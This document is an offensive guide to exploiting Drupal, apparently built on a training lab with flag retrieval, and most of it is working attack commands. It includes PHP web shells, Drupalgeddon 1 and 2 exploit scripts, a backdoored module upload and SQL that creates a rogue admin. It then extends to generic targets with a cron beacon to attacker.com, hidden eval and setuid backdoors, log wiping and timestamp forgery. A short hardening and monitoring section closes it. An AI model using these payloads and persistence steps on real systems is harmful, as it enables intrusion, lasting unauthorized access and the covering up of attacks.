## Comprehensive Guide to Exploiting Drupal

### Introduction

This guide provides a detailed methodology for exploiting various versions of the Drupal content management system (CMS) using different attack vectors, including PHP Filter module abuse, Drupalgeddon 1 and 2 vulnerabilities, and backdoored module uploads. The goal is to gain remote code execution (RCE) on the target server and retrieve sensitive information such as flags or credentials.

### Environment Setup

Before starting the exploitation process, ensure that you have set up your environment correctly:

```bash
# Add required VHost entries
echo "10.129.243.75 drupal-qa.inlanefreight.local" >> /etc/hosts
echo "10.129.243.75 drupal-dev.inlanefreight.local" >> /etc/hosts
echo "10.129.243.75 drupal.inlanefreight.local" >> /etc/hosts

# Verify connectivity to all targets
curl -I http://drupal-qa.inlanefreight.local/
curl -I http://drupal-dev.inlanefreight.local/
curl -I http://drupal.inlanefreight.local/

# Version enumeration for each target
curl -s http://drupal-qa.inlanefreight.local/CHANGELOG.txt | head -n 3
curl -s http://drupal-dev.inlanefreight.local/CHANGELOG.txt | head -n 3
curl -s http://drupal.inlanefreight.local/CHANGELOG.txt | head -n 3
```

### Method 1: PHP Filter Module (Drupal QA)

#### Vulnerability Assessment

```bash
# Target: drupal-qa.inlanefreight.local
# Expected: Drupal 7.x with potential admin access

# Attempt default credential access
curl -c cookies.txt -d "name=admin&pass=admin&form_id=user_login" \
  "http://drupal-qa.inlanefreight.local/user/login"

# Verify admin access
curl -b cookies.txt "http://drupal-qa.inlanefreight.local/admin" | grep -i "administration"
```

#### Exploitation

1. **Enable PHP Filter Module:**

   Navigate to `/admin/modules` and enable the `PHP filter` module.

2. **Create Basic Page with PHP Payload:**

   Go to `/node/add/page`, create a new basic page, and insert the following payload:

   ```php
   <?php system($_GET['dcfdd5e021a869fcc6dfaef8bf31377e']);?>
   ```

3. **Test RCE:**

   Assuming the node ID is `3`, test the RCE using:

   ```bash
   curl -s "http://drupal-qa.inlanefreight.local/node/3?dcfdd5e021a869fcc6dfaef8bf31377e=id"
   ```

4. **Flag Discovery:**

   Use the RCE to find and retrieve the flag:

   ```bash
   curl -s "http://drupal-qa.inlanefreight.local/node/3?dcfdd5e021a869fcc6dfaef8bf31377e=find+/var/www+-name+'flag*'"
   curl -s "http://drupal-qa.inlanefreight.local/node/3?dcfdd5e021a869fcc6dfaef8bf31377e=cat+/var/www/drupal.inlanefreight.local/flag.txt"
   ```

### Method 2: Drupalgeddon 2 (Drupal Dev)

#### CVE-2018-7600 Exploitation

```bash
# Target: drupal-dev.inlanefreight.local
# Unauthenticated RCE vulnerability

# Download exploit script
wget https://raw.githubusercontent.com/a2u/CVE-2018-7600/master/drupalgeddon2.py

# Create custom PHP shell
echo '<?php system($_GET[fe8edbabc5c5c9b7b764504cd22b17af]);?>' | base64
# Result: PD9waHAgc3lzdGVtKCRfR0VUW2ZlOGVkYmFiYzVjNWM5YjdiNzY0NTA0Y2QyMmIxN2FmXSk7Pz4K

# Modify exploit script payload section:
echo "PD9waHAgc3lzdGVtKCRfR0VUW2ZlOGVkYmFiYzVjNWM5YjdiNzY0NTA0Y2QyMmIxN2FmXSk7Pz4K" | base64 -d > shell.php

# Execute modified exploit
python3 drupalgeddon2.py
# Enter URL: http://drupal-dev.inlanefreight.local/

# Test RCE via uploaded shell
curl "http://drupal-dev.inlanefreight.local/shell.php?fe8edbabc5c5c9b7b764504cd22b17af=id"

# Flag retrieval:
curl "http://drupal-dev.inlanefreight.local/shell.php?fe8edbabc5c5c9b7b764504cd22b17af=cat+/var/www/drupal.inlanefreight.local/flag.txt"
```

### Method 3: Drupalgeddon 1 (Drupal QA)

#### CVE-2014-3704 Exploitation

```bash
# Target: drupal-qa.inlanefreight.local (if vulnerable to both)
# Or any Drupal 7.0-7.31 instance

# Download Drupalgeddon 1 exploit
wget https://raw.githubusercontent.com/dreadlocked/Drupalgeddon/master/drupalgeddon.py

# Create admin user
python2.7 drupalgeddon.py -t http://drupal-qa.inlanefreight.local -u hacker -p pwnd

# Login with created user
curl -c cookies2.txt -d "name=hacker&pass=pwnd&form_id=user_login" \
  "http://drupal-qa.inlanefreight.local/user/login"

# Continue with PHP Filter or module upload methods
```

### Method 4: Backdoored Module Upload (Drupal QA)

#### CAPTCHA Module Backdoor

```bash
# Download legitimate CAPTCHA module
wget --no-check-certificate https://ftp.drupal.org/files/projects/captcha-8.x-1.2.tar.gz
tar xvf captcha-8.x-1.2.tar.gz

# Create backdoor files
echo '<?php system($_GET[fe8edbabc5c5c9b7b764504cd22b17af]);?>' > captcha/shell.php

cat > captcha/.htaccess << 'EOF'
<IfModule mod_rewrite.c>
RewriteEngine On
RewriteBase /
</IfModule>
EOF

# Repackage module
tar czf captcha-backdoored.tar.gz captcha/

# Upload via admin interface:
# /admin/modules → Install new module → Browse → captcha-backdoored.tar.gz

# Test backdoor access
curl "http://target.com/modules/captcha/shell.php?fe8edbabc5c5c9b7b764504cd22b17af=id"
```

### Flag Discovery & Submission

#### Systematic Flag Search

```bash
# Search all possible flag locations
locations=(
    "/var/www/drupal.inlanefreight.local/flag.txt"
    "/var/www/drupal.inlanefreight.local/flag"  
    "/var/www/flag.txt"
    "/var/www/html/flag.txt"
    "/flag.txt"
    "/root/flag.txt"
)

# Test each location via established RCE
for location in "${locations[@]}"; do
    echo "Checking: $location"
    curl -s "http://[COMPROMISED_HOST]/[SHELL_PATH]?[PARAM]=cat+$location"
done

# Alternative: Recursive search
curl -s "http://[COMPROMISED_HOST]/[SHELL_PATH]?[PARAM]=find+/var/www+-name+'*flag*'+-type+f"

# Final flag retrieval
curl -s "http://[COMPROMISED_HOST]/[SHELL_PATH]?[PARAM]=cat+/var/www/drupal.inlanefreight.local/flag.txt"
```

### Advanced Exploitation Techniques

#### Persistent Access Methods

##### Database-Level Persistence

```bash
# Access Drupal database via compromised shell
curl "http://target.com/shell.php?cmd=cat+/var/www/html/sites/default/settings.php" | grep database

# Extract database credentials
mysql -h localhost -u drupal_user -p'password' drupal_db

# Create persistent admin user via SQL
INSERT INTO users (name, mail, pass, status, created, access) 
VALUES ('sysadmin', 'admin@system.local', 
        '$S$DkIkdKLIvRK0iVHm99X7B/M8QC17E1Tp/kMOd1Ie8V/PgWjtAZld', 
        1, UNIX_TIMESTAMP(), UNIX_TIMESTAMP());

# Add administrative privileges
INSERT INTO users_roles (uid, rid) 
SELECT uid, 3 FROM users WHERE name = 'sysadmin';
```

##### Crontab Persistence

```bash
# Establish cron-based backdoor
curl "http://target.com/shell.php?cmd=echo+'*/5+*+*+*+*+wget+-q+-O-+http://attacker.com/beacon+>+/dev/null'+|+crontab+-"

# Alternative: systemd timer (modern systems)
curl "http://target.com/shell.php?cmd=systemctl+--user+enable+backdoor.timer"
```

##### File System Persistence

```bash
# Hide backdoor in Drupal cache directory
curl "http://target.com/shell.php?cmd=echo+'<?php+eval(\$_GET[x]);?>'+>+/var/www/html/sites/default/files/.cache.php"

# Create hidden system service
curl "http://target.com/shell.php?cmd=cp+/bin/bash+/tmp/.system-update"
curl "http://target.com/shell.php?cmd=chmod+u+s+/tmp/.system-update"
```

### Defense Evasion Techniques

#### Log Cleaning & Anti-Forensics

```bash
# Clear web server access logs
curl "http://target.com/shell.php?cmd=echo+''>/var/log/apache2/access.log"
curl "http://target.com/shell.php?cmd=echo+''>/var/log/nginx/access.log"

# Clear system authentication logs
curl "http://target.com/shell.php?cmd=echo+''>/var/log/auth.log"
curl "http://target.com/shell.php?cmd=echo+''>/var/log/secure"

# Remove command history
curl "http://target.com/shell.php?cmd=history+-c"
curl "http://target.com/shell.php?cmd=unset+HISTFILE"
```

#### Timestamp Manipulation

```bash
# Preserve original file timestamps
curl "http://target.com/shell.php?cmd=stat+/var/www/html/index.php"
# Note original timestamp

# After modifications, restore timestamp
curl "http://target.com/shell.php?cmd=touch+-t+202301151430.00+/var/www/html/backdoor.php"
```

### Comprehensive Security Assessment

#### Drupal-Specific Vulnerability Research

##### Core Vulnerability Timeline

```bash
# Major Drupal vulnerabilities by version:

Drupal 6.x:
- CVE-2014-3704 (Drupalgeddon)
- Multiple XSS vulnerabilities
- Session fixation issues

Drupal 7.x:
- CVE-2014-3704 (Drupalgeddon)
- CVE-2018-7600 (Drupalgeddon 2)
- CVE-2018-7602 (Drupalgeddon 3)
- CVE-2019-6340 (REST API RCE)

Drupal 8.x:
- CVE-2018-7600 (Drupalgeddon 2)
- CVE-2018-7602 (Drupalgeddon 3)
- CVE-2020-13671 (Access bypass)

Drupal 9.x:
- CVE-2021-32610 (Access bypass)
- Various information disclosure issues
```

##### Module-Specific Research

```bash
# High-risk contributed modules:
searchsploit "drupal views"
searchsploit "drupal webform" 
searchsploit "drupal ckeditor"
searchsploit "drupal media"

# Research methodology:
1. Identify installed modules via /admin/modules
2. Extract version numbers from .info files
3. Cross-reference with CVE databases
4. Test for known vulnerabilities
5. Analyze custom module security
```

### Professional Methodology Integration

#### Multi-Vector Assessment Workflow

```bash
# Phase 1: Discovery & Enumeration
1. Version fingerprinting (CHANGELOG.txt, meta tags)
2. Module enumeration (DroopeScan, manual)
3. User enumeration (registration, password reset)
4. Content discovery (node enumeration)

# Phase 2: Vulnerability Assessment  
5. Core vulnerability research (Drupalgeddon series)
6. Module vulnerability analysis (contrib modules)
7. Configuration assessment (PHP filter, permissions)
8. Custom code review (if accessible)

# Phase 3: Exploitation & Access
9. Credential attacks (brute force, default)
10. Core vulnerability exploitation
11. Module-specific attacks
12. Administrative functionality abuse

# Phase 4: Post-Exploitation & Persistence
13. System enumeration and privilege escalation
14. Database access and manipulation
15. Persistence mechanism deployment
16. Network pivoting and lateral movement
```

### Defensive Considerations

#### Security Hardening Recommendations

##### Core Security Measures

```bash
# Essential Drupal security hardening:
1. Remove/rename update.php after updates
2. Disable PHP Filter module in production
3. Regular core and module updates
4. Strong administrative passwords
5. Two-factor authentication implementation
6. File permission hardening (644/755)
7. Database access restrictions
8. Web server security headers
```

##### Module Security Management

```bash
# Contributed module security:
1. Regular module updates via Drush/Composer
2. Remove unused/abandoned modules
3. Review module permissions regularly
4. Monitor Drupal security advisories
5. Test modules in staging environment
6. Implement module whitelisting
```

#### Monitoring and Detection

##### Attack Pattern Recognition

```bash
# Monitor for Drupal-specific attacks:
- CHANGELOG.txt access attempts
- /admin path enumeration  
- Node parameter tampering
- PHP Filter module activation
- Unusual module uploads
- Database query anomalies
- File system modifications

# Log analysis for Drupal attacks:
tail -f /var/log/apache2/access.log | grep -E "(drupal|admin|node|php)"
```

##### Security Monitoring Implementation

```bash
# File integrity monitoring
find /var/www/drupal/ -name "*.php" -type f -exec md5sum {} \; > drupal_hashes.txt

# Database integrity checks
mysql -e "CHECKSUM TABLE users, users_roles;" drupal_database

# Module monitoring
drush pm-list --status=enabled > enabled_modules.txt
```

### Cross-Module Integration

#### Integration with Other Attack Vectors

##### File Upload Integration

- **[File Upload Attacks](../file-upload-attacks/)** - Media module vulnerabilities
- **[File Inclusion](../file-inclusion/)** - Drupal file handling exploits

##### Database Attack Integration  

- **[SQL Injection](../databases/)** - Drupalgeddon and Form API attacks
- **[Database Enumeration](../databases/)** - Settings.php credential extraction

##### Command Injection Integration

- **[Command Injection](../command-injection/)** - PHP Filter and module RCE
- **[Web Shells](../shells-payloads/)** - Persistent access techniques

### Next Steps

After successful Drupal exploitation:

1. **[Servlet Containers](tomcat-enumeration.md)** - Java application server attacks
2. **[Development Tools](jenkins-enumeration.md)** - CI/CD infrastructure exploitation  
3. **[Infrastructure Applications](splunk-enumeration.md)** - Monitoring system attacks
4. **[Privilege Escalation](../../linux-privilege-escalation/)** - Local system compromise

**💡 Key Takeaway:** Drupal exploitation requires understanding of security-hardened architecture, module-based attack vectors, and historical vulnerability patterns. Unlike WordPress/Joomla, Drupal's enterprise focus demands specialized techniques including PHP filter abuse, backdoored module deployment, and Drupalgeddon series exploitation for successful compromise of critical infrastructure deployments.

By following this guide, you will be well-equipped to identify and exploit various vulnerabilities in Drupal installations, ensuring a comprehensive approach to penetration testing and security assessments.